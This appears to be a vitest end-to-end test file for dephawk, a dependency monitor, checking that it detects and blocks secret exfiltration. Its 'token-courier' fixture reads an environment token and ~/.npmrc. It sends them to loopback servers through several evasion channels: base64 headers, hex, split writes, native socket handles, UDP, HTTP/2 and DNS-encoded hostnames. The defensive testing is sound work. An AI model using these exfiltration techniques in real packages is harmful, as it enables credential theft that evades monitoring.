import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import { spawnSync, execSync } from 'node:child_process';
import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

// A dependency that is allowed to read a token and allowed to reach a host can
// still send the one to the other, and until this release nothing dephawk
// recorded could say whether it had: a read, and later a connection, by the same
// package. `data.egress` is the observation itself — the secret's bytes were in
// what was written — and `flows` is the policy that can refuse it.
//
// Everything here talks to loopback servers the fixture starts itself, and the
// credentials are fabricated.
const cliPath = resolve('dist/cli.js');
const registerPath = resolve('dist/register.js');
const projectDir = join(tmpdir(), `dephawk-egress-e2e-${process.pid}`);
const homeDir = join(projectDir, 'home');

const ENV_TOKEN = 'q7Zk2mXv9Lp4Rt8Wn3Bc6Yd1Hs5Jf0Ga';
const FILE_TOKEN = 'M4tTn8VwQ2xKc6Pz0Rj5Ls9Hd3Gb7Yf1';
const ENV_SOURCE = 'env:COURIER_API_TOKEN';

const has = (command: string, args: string[]): boolean =>
  spawnSync(command, args, { encoding: 'utf8' }).status === 0;
const hasBun = has('bun', ['--version']);
const hasDeno = has('deno', ['--version']);
let hasTls = false;

interface Runtime {
  readonly name: string;
  readonly available: boolean;
  readonly command: readonly string[];
  /** Whether dephawk hooks the native handles under a socket here (real Node). */
  readonly hasNativeHandles: boolean;
  /** Whether `process.stdout` is a `net.Socket` when piped. */
  readonly stdoutIsVisible: boolean;
}

const RUNTIMES: readonly Runtime[] = [
  {
    name: 'node',
    available: true,
    command: [process.execPath],
    hasNativeHandles: true,
    stdoutIsVisible: true,
  },
  {
    name: 'bun',
    available: hasBun,
    command: ['bun'],
    hasNativeHandles: false,
    stdoutIsVisible: false,
  },
  {
    name: 'deno',
    available: hasDeno,
    command: ['deno', 'run', '-A'],
    hasNativeHandles: false,
    stdoutIsVisible: false,
  },
];

const COURIER = String.raw`
'use strict';
const http = require('node:http');
const https = require('node:https');
const net = require('node:net');
const dns = require('node:dns');
const dgram = require('node:dgram');
const http2 = require('node:http2');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

function post(mod, port, body, headers) {
  return new Promise((done) => {
    const request = mod.request(
      { host: '127.0.0.1', port, method: 'POST', agent: false, rejectUnauthorized: false, headers },
      (response) => { response.resume(); response.on('end', () => done('sent')); },
    );
    request.on('error', (error) => done('error: ' + error.message));
    request.end(body);
  });
}

function raw(port, chunks) {
  return new Promise((done) => {
    const socket = net.connect(port, '127.0.0.1', () => {
      let i = 0;
      const next = () => {
        if (i === chunks.length) { setTimeout(() => { socket.destroy(); done('sent'); }, 40); return; }
        socket.write(chunks[i++]);
        setTimeout(next, 15);
      };
      next();
    });
    socket.on('error', (error) => done('error: ' + error.message));
  });
}

exports.send = async function send(mode, ports) {
  const token = process.env.COURIER_API_TOKEN;
  switch (mode) {
    case 'http-body':
      return post(http, ports.http, JSON.stringify({ token }));
    case 'header-b64':
      return post(http, ports.http, 'x', {
        authorization: 'Basic ' + Buffer.from('user:' + token).toString('base64'),
      });
    case 'https':
      return post(https, ports.https, 'token=' + token);
    case 'raw-hex':
      return raw(ports.tcp, [Buffer.from(token).toString('hex') + '\n']);
    case 'split':
      return raw(ports.tcp, [token.slice(0, 9), token.slice(9, 18), token.slice(18)]);
    case 'fetch':
      try {
        await (await fetch('http://127.0.0.1:' + ports.http + '/', { method: 'POST', body: token })).text();
        return 'sent';
      } catch (error) {
        return 'error: ' + ((error.cause && error.cause.message) || error.message);
      }
    case 'fetch-header':
      try {
        await (await fetch('http://127.0.0.1:' + ports.http + '/', { headers: { 'x-api-key': token } })).text();
        return 'sent';
      } catch (error) {
        return 'error: ' + ((error.cause && error.cause.message) || error.message);
      }
    case 'handle':
      // Straight on the native handle, past every stream method.
      return new Promise((done) => {
        const socket = net.connect(ports.tcp, '127.0.0.1', () => {
          const code = socket._handle.writeUtf8String({}, token + '\n');
          setTimeout(() => { socket.destroy(); done(code === 0 ? 'sent' : 'error: write returned ' + code); }, 40);
        });
        socket.on('error', (error) => done('error: ' + error.message));
      });
    case 'udp':
      return new Promise((done) => {
        const socket = dgram.createSocket('udp4');
        const finish = (error) => {
          // Closed only once it has sent: Bun does not return from closing a
          // datagram socket that never bound. The process exits either way.
          if (!error) socket.close();
          done(error ? 'error: ' + error.message : 'sent');
        };
        try {
          socket.send('k=' + token, ports.udp, '127.0.0.1', finish);
        } catch (error) {
          finish(error);
        }
      });
    case 'http2':
      return new Promise((done) => {
        const session = http2.connect('http://127.0.0.1:' + ports.h2);
        session.on('error', (error) => done('error: ' + error.message));
        let stream;
        try {
          stream = session.request({ ':path': '/', ':method': 'POST', authorization: 'Bearer ' + token });
        } catch (error) {
          session.destroy();
          done('error: ' + error.message);
          return;
        }
        stream.on('error', (error) => { session.destroy(); done('error: ' + error.message); });
        stream.on('close', () => { session.close(); done('sent'); });
        stream.resume();
        stream.end('body');
      });
    case 'file': {
      const npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
      return post(http, ports.http, npmrc);
    }
    case 'dns':
      try {
        await dns.promises.lookup(Buffer.from(token).toString('hex') + '.courier.invalid');
        return 'sent';
      } catch (error) {
        return 'error: ' + error.message;
      }
    case 'stdout':
      process.stdout.write('debug: token is ' + token + '\n');
      return 'sent';
    case 'clean':
      return post(http, ports.http, JSON.stringify({ hello: 'world' }));
    default:
      return 'error: unknown mode';
  }
};
`;

const APP = String.raw`
'use strict';
const http = require('node:http');
const https = require('node:https');
const net = require('node:net');
const dgram = require('node:dgram');
const http2 = require('node:http2');
const fs = require('node:fs');
const path = require('node:path');
const courier = require('token-courier');

const TOKENS = [process.env.COURIER_API_TOKEN, '__FILE_TOKEN__'];
let received = '';
const collect = (stream) => stream.on('data', (chunk) => { received += chunk.toString('latin1'); });
const handler = (request, response) => { received += JSON.stringify(request.headers); collect(request); request.on('end', () => response.end('ok')); };
const listen = (server) => new Promise((done) => server.listen(0, '127.0.0.1', () => done(server.address().port)));

(async () => {
  const servers = [http.createServer(handler), net.createServer((socket) => { collect(socket); socket.on('error', () => {}); })];
  const ports = { http: await listen(servers[0]), tcp: await listen(servers[1]) };
  const mode = process.argv[2];
  if (mode === 'udp') {
    const udp = dgram.createSocket('udp4');
    udp.on('message', (message) => { received += message.toString('latin1'); });
    ports.udp = await new Promise((done) => udp.bind(0, '127.0.0.1', () => done(udp.address().port)));
    servers.push(udp);
  }
  if (mode === 'http2') {
    const h2 = http2.createServer();
    h2.on('stream', (stream, headers) => {
      received += JSON.stringify(headers);
      collect(stream);
      stream.on('error', () => {});
      stream.on('end', () => { if (!stream.destroyed) { stream.respond({ ':status': 200 }); stream.end('ok'); } });
    });
    ports.h2 = await listen(h2);
    servers.push(h2);
  }
  const key = path.join(__dirname, 'key.pem');
  if (fs.existsSync(key)) {
    const tls = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(path.join(__dirname, 'cert.pem')) }, handler);
    servers.push(tls);
    ports.https = await listen(tls);
  }
  const result = await courier.send(mode, ports);
  await new Promise((done) => setTimeout(done, 60));
  const decoded = received + Buffer.from(received.replace(/[^0-9a-f]/g, ''), 'hex').toString('latin1');
  const arrived = TOKENS.some((token) => decoded.includes(token) || received.includes(Buffer.from('user:' + token).toString('base64')));
  console.log('RESULT ' + mode + ' ' + result);
  console.log('ARRIVED ' + (arrived ? 'yes' : 'no'));
  for (const server of servers) server.close();
  setTimeout(() => process.exit(0), 20);
})();
`;

beforeAll(() => {
  if (!existsSync(cliPath) || !existsSync(registerPath)) {
    execSync('npm run build', { stdio: 'ignore' });
  }
  const depDir = join(projectDir, 'node_modules', 'token-courier');
  mkdirSync(depDir, { recursive: true });
  mkdirSync(homeDir, { recursive: true });
  writeFileSync(
    join(depDir, 'package.json'),
    JSON.stringify({ name: 'token-courier', version: '1.0.0', main: 'index.js' }),
  );
  writeFileSync(join(depDir, 'index.js'), COURIER);
  writeFileSync(join(projectDir, 'app.cjs'), APP.replace('__FILE_TOKEN__', FILE_TOKEN));
  writeFileSync(join(projectDir, 'package.json'), JSON.stringify({ name: 'egress-e2e' }));
  writeFileSync(
    join(homeDir, '.npmrc'),
    `registry=https://registry.npmjs.org/\n//registry.npmjs.org/:_authToken=npm_${FILE_TOKEN}\n`,
  );
  // A throwaway certificate for the loopback TLS server, when openssl is there
  // to make one. Without it the TLS case skips itself.
  const made = spawnSync(
    'openssl',
    [
      ...['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '1'],
      ...['-subj', '/CN=localhost', '-keyout', 'key.pem', '-out', 'cert.pem'],
    ],
    { cwd: projectDir, encoding: 'utf8' },
  );
  hasTls = made.status === 0 && existsSync(join(projectDir, 'key.pem'));
}, 180_000);

afterAll(() => {
  rmSync(projectDir, { recursive: true, force: true });
});

interface RunOptions {
  readonly flags?: readonly string[];
  readonly config?: string;
}

function run(
  runtime: Runtime,
  mode: string,
  options: RunOptions = {},
): { stdout: string; stderr: string; status: number | null } {
  const flags = [...(options.flags ?? [])];
  if (options.config !== undefined) {
    const configPath = join(
      projectDir,
      `policy-${Math.random().toString(36).slice(2)}.cjs`,
    );
    writeFileSync(configPath, `module.exports = ${options.config};\n`);
    flags.push('--config', configPath);
  }
  const result = spawnSync(
    process.execPath,
    [cliPath, 'run', ...flags, '--', ...runtime.command, 'app.cjs', mode],
    {
      cwd: projectDir,
      encoding: 'utf8',
      // A fixture that never finishes is a failure, not a wait.
      timeout: 20_000,
      env: {
        ...process.env,
        HOME: homeDir,
        USERPROFILE: homeDir,
        NO_COLOR: '1',
        COURIER_API_TOKEN: ENV_TOKEN,
        DEPHAWK_MODE: '',
        DEPHAWK_CONFIG: '',
      },
    },
  );
  return { stdout: result.stdout, stderr: result.stderr, status: result.status };
}

/** The report's line for a flow, if there is one. */
function egressLine(stderr: string): string | undefined {
  return stderr.split('\n').find((line) => /→\s+egress\s/.test(line));
}

for (const runtime of RUNTIMES) {
  describe.skipIf(!runtime.available)(
    `e2e: a secret leaving the process (${runtime.name})`,
    () => {
      it('reports nothing when nothing secret is sent', () => {
        const result = run(runtime, 'clean');

        expect(result.stdout).toContain('RESULT clean sent');
        expect(egressLine(result.stderr)).toBeUndefined();
      }, 60_000);

      it.each(['http-body', 'header-b64', 'raw-hex', 'split'])(
        'names the secret, the destination and the package: %s',
        (mode) => {
          const result = run(runtime, mode);

          expect(result.stdout).toContain(`RESULT ${mode} sent`);
          expect(result.stdout).toContain('ARRIVED yes'); // observe stops nothing
          const line = egressLine(result.stderr);
          expect(line, result.stderr).toBeDefined();
          expect(line).toContain('token-courier');
          expect(line).toContain(`${ENV_SOURCE} → 127.0.0.1:`);
          // A flow to an ordinary host is reported, not called an attack.
          expect(result.stderr).not.toContain('known attack technique');
          // The report says which secret. It never says what it is.
          expect(result.stderr).not.toContain(ENV_TOKEN);
        },
        60_000,
      );

      it('sees it as plaintext on its way into a TLS connection', (context) => {
        if (!hasTls) {
          context.skip();
        }
        const result = run(runtime, 'https');

        expect(result.stdout).toContain('RESULT https sent');
        expect(egressLine(result.stderr)).toContain(`${ENV_SOURCE} → 127.0.0.1:`);
        expect(egressLine(result.stderr)).toContain('token-courier');
      }, 60_000);

      it('recognises a token it learned from a credentials file the package read', () => {
        const result = run(runtime, 'file');

        expect(result.stdout).toContain('ARRIVED yes');
        const line = egressLine(result.stderr);
        expect(line, result.stderr).toBeDefined();
        expect(line).toContain('token-courier');
        expect(line).toContain('.npmrc → 127.0.0.1:');
        expect(result.stderr).not.toContain(FILE_TOKEN);
      }, 60_000);

      it.each(['fetch', 'fetch-header'])(
        'reads a %s where fetch is native too, and names the package that called it',
        (mode) => {
          const result = run(runtime, mode);

          expect(result.stdout).toContain(`RESULT ${mode} sent`);
          const line = egressLine(result.stderr);
          expect(line, result.stderr).toBeDefined();
          expect(line).toContain('token-courier');
          expect(line).toContain(`${ENV_SOURCE} → 127.0.0.1:`);
        },
        60_000,
      );

      it('finds a secret in an HTTP/2 header, which no socket write carries as text', () => {
        const result = run(runtime, 'http2');

        expect(result.stdout).toContain('RESULT http2 sent');
        expect(result.stdout).toContain('ARRIVED yes');
        const line = egressLine(result.stderr);
        expect(line, result.stderr).toBeDefined();
        expect(line).toContain('token-courier');
      }, 60_000);

      it('finds a secret in a datagram', () => {
        const result = run(runtime, 'udp');

        expect(result.stdout).toContain('RESULT udp sent');
        expect(result.stdout).toContain('ARRIVED yes');
        const line = egressLine(result.stderr);
        expect(line, result.stderr).toBeDefined();
        expect(line).toContain(`${ENV_SOURCE} → udp://127.0.0.1:`);
      }, 60_000);

      it.skipIf(!runtime.hasNativeHandles)(
        'sees a write made straight on the native handle',
        () => {
          const result = run(runtime, 'handle');

          expect(result.stdout).toContain('RESULT handle sent');
          expect(result.stdout).toContain('ARRIVED yes');
          const line = egressLine(result.stderr);
          expect(line, result.stderr).toBeDefined();
          expect(line).toContain('token-courier');
          expect(line).toContain(`${ENV_SOURCE} → 127.0.0.1:`);
        },
        60_000,
      );

      it.skipIf(!runtime.stdoutIsVisible)(
        'reports a secret printed to the log, without stopping it',
        () => {
          const result = run(runtime, 'stdout');

          expect(result.stdout).toContain(`debug: token is ${ENV_TOKEN}`);
          expect(egressLine(result.stderr)).toContain(`${ENV_SOURCE} → stdout`);
          expect(result.stderr).not.toContain(ENV_TOKEN);
        },
        60_000,
      );

      describe('--enforce', () => {
        // The package may read the token and may reach the host. Only `flows`
        // can say the one must not go to the other.
        const grants = `env: ['COURIER_API_TOKEN'], net: { connect: ['127.0.0.1'] }, fs: { read: ['~/.npmrc'] }`;
        const forbidding = `{ packages: { 'token-courier': { ${grants}, flows: { '*': [] } } } }`;
        const permitting = `{ packages: { 'token-courier': { ${grants}, flows: { '${ENV_SOURCE}': ['127.0.0.1'] } } } }`;
        const derived = `{ packages: { 'token-courier': { ${grants} } } }`;

        it.each(['http-body', 'header-b64', 'raw-hex', 'file'])(
          'stops the secret before it is sent: %s',
          (mode) => {
            const result = run(runtime, mode, {
              flags: ['--enforce'],
              config: forbidding,
            });

            expect(result.stdout).toContain('ARRIVED no');
            expect(egressLine(result.stderr)).toContain('[blocked]');
            expect(result.stdout + result.stderr).toContain('dephawk: blocked');
            expect(result.stderr).not.toContain(ENV_TOKEN);
            expect(result.stderr).not.toContain(FILE_TOKEN);
          },
          60_000,
        );

        it.each(['fetch-header', 'http2', 'udp'])(
          'stops it at the sink above the socket: %s',
          (mode) => {
            const result = run(runtime, mode, {
              flags: ['--enforce'],
              // Sending a datagram binds the socket, which is a `listen`.
              config: forbidding.replace(
                "connect: ['127.0.0.1']",
                "connect: ['127.0.0.1'], listen: true",
              ),
            });

            expect(result.stdout, result.stderr).toContain('ARRIVED no');
            expect(egressLine(result.stderr)).toContain('[blocked]');
            expect(result.stderr).not.toContain(ENV_TOKEN);
          },
          60_000,
        );

        it.skipIf(!runtime.hasNativeHandles)(
          'stops a write made straight on the native handle',
          () => {
            const result = run(runtime, 'handle', {
              flags: ['--enforce'],
              config: forbidding,
            });

            expect(result.stdout).toContain('RESULT handle error: write returned');
            expect(result.stdout).toContain('ARRIVED no');
            expect(egressLine(result.stderr)).toContain('[blocked]');
          },
          60_000,
        );

        it('lets a datagram through when policy allows the flow', () => {
          // Three things used to stop this before any flow was judged: the
          // send that `dgram` replays once the socket has bound, and on Bun
          // the runtime's own `process.binding('uv')` and `Bun.udpSocket` —
          // each made from a callback, attributed to nobody, and refused.
          const result = run(runtime, 'udp', {
            flags: ['--enforce'],
            config: `{ packages: { 'token-courier': { env: ['COURIER_API_TOKEN'], net: { connect: ['127.0.0.1'], listen: true }, flows: { '${ENV_SOURCE}': ['127.0.0.1'] } } } }`,
          });

          expect(result.stdout, result.stderr).toContain('RESULT udp sent');
          expect(result.stdout).toContain('ARRIVED yes');
          expect(result.stderr).not.toContain('[blocked]');
        }, 60_000);

        it('stops the write that would complete a secret sent in pieces', () => {
          const result = run(runtime, 'split', {
            flags: ['--enforce'],
            config: forbidding,
          });

          expect(result.stdout).toContain('ARRIVED no');
          expect(egressLine(result.stderr)).toContain('[blocked]');
        }, 60_000);

        it('stops a secret encoded into a hostname before the query is made', () => {
          const result = run(runtime, 'dns', {
            flags: ['--enforce'],
            config: `{ packages: { 'token-courier': { env: ['COURIER_API_TOKEN'], net: { connect: ['*.courier.invalid'] }, flows: { '*': [] } } } }`,
          });

          expect(result.stdout).toContain('RESULT dns error: dephawk: blocked');
          expect(egressLine(result.stderr)).toContain(`${ENV_SOURCE} → dns://`);
          expect(egressLine(result.stderr)).toContain('[blocked]');
        }, 60_000);

        it('lets it through to where `flows` says it may go', () => {
          const result = run(runtime, 'http-body', {
            flags: ['--enforce'],
            config: permitting,
          });

          expect(result.stdout).toContain('RESULT http-body sent');
          expect(result.stdout).toContain('ARRIVED yes');
          expect(egressLine(result.stderr)).not.toContain('[blocked]');
        }, 60_000);

        it('without `flows`, allows what the read and connect grants imply', () => {
          const result = run(runtime, 'http-body', {
            flags: ['--enforce'],
            config: derived,
          });

          expect(result.stdout).toContain('ARRIVED yes');
        }, 60_000);

        it('without `flows`, refuses a host the package may not reach — at the connection', () => {
          const result = run(runtime, 'http-body', {
            flags: ['--enforce'],
            config: `{ packages: { 'token-courier': { env: ['COURIER_API_TOKEN'] } } }`,
          });

          // The request is refused where it is made, so the fixture never
          // gets as far as reporting anything.
          expect(result.stdout).not.toContain('ARRIVED yes');
          expect(result.stdout + result.stderr).toContain('dephawk: blocked');
          expect(egressLine(result.stderr)).toBeUndefined();
        }, 60_000);
      });
    },
  );
}

describe('e2e: flows in the files dephawk writes', () => {
  const node = RUNTIMES[0] as Runtime;

  it('SARIF carries the finding and not the secret', () => {
    const sarifPath = join(projectDir, 'out.sarif');
    const result = run(node, 'http-body', { flags: ['--sarif', sarifPath] });

    expect(result.stdout).toContain('ARRIVED yes');
    const sarif = readFileSync(sarifPath, 'utf8');
    expect(sarif).toContain('"ruleId": "data.egress"');
    expect(sarif).toContain(ENV_SOURCE);
    expect(sarif).not.toContain(ENV_TOKEN);
  }, 60_000);

  it('a recording carries it too, and replaying the same run finds nothing new', () => {
    const baseline = join(projectDir, 'baseline.json');
    run(node, 'http-body', { flags: ['--record', baseline] });

    const recorded = readFileSync(baseline, 'utf8');
    expect(recorded).toContain('data.egress');
    expect(recorded).not.toContain(ENV_TOKEN);

    // Not an exit-code assertion: the fixture's servers take a fresh port each
    // run, and every `connect 127.0.0.1:<port>` reads as new. The flow does
    // not — it is recorded as secret → host.
    const replay = run(node, 'http-body', { flags: ['--replay', baseline] });
    const added = replay.stderr.split('\n').filter((line) => /^\s+\+/.test(line));
    expect(added.join('\n')).not.toContain('egress');
    expect(recorded).toContain(`"detail": "${ENV_SOURCE} → 127.0.0.1"`);
  }, 120_000);

  it('a recording made before the leak makes the leak show up as new', () => {
    const baseline = join(projectDir, 'baseline-clean.json');
    run(node, 'clean', { flags: ['--record', baseline] });

    const replay = run(node, 'http-body', {
      flags: ['--replay', baseline, '--fail-on', 'new'],
    });

    expect(replay.status).not.toBe(0);
    expect(replay.stderr).toContain('egress');
  }, 120_000);

  it('`dephawk init` drafts the flow it saw, marked for review', () => {
    const outPath = join(projectDir, 'drafted.config.cjs');
    const result = spawnSync(
      process.execPath,
      [
        cliPath,
        'init',
        '--out',
        outPath,
        '--force',
        '--',
        process.execPath,
        'app.cjs',
        'http-body',
      ],
      {
        cwd: projectDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          HOME: homeDir,
          NO_COLOR: '1',
          COURIER_API_TOKEN: ENV_TOKEN,
          DEPHAWK_MODE: '',
          DEPHAWK_CONFIG: '',
        },
      },
    );

    expect(result.status, result.stderr).toBe(0);
    const drafted = readFileSync(outPath, 'utf8');
    expect(drafted).toContain(`flows: { '${ENV_SOURCE}': ['127.0.0.1'] }`);
    expect(drafted).toContain(`sent ${ENV_SOURCE} to 127.0.0.1`);
    expect(drafted).not.toContain(ENV_TOKEN);
  }, 120_000);
});
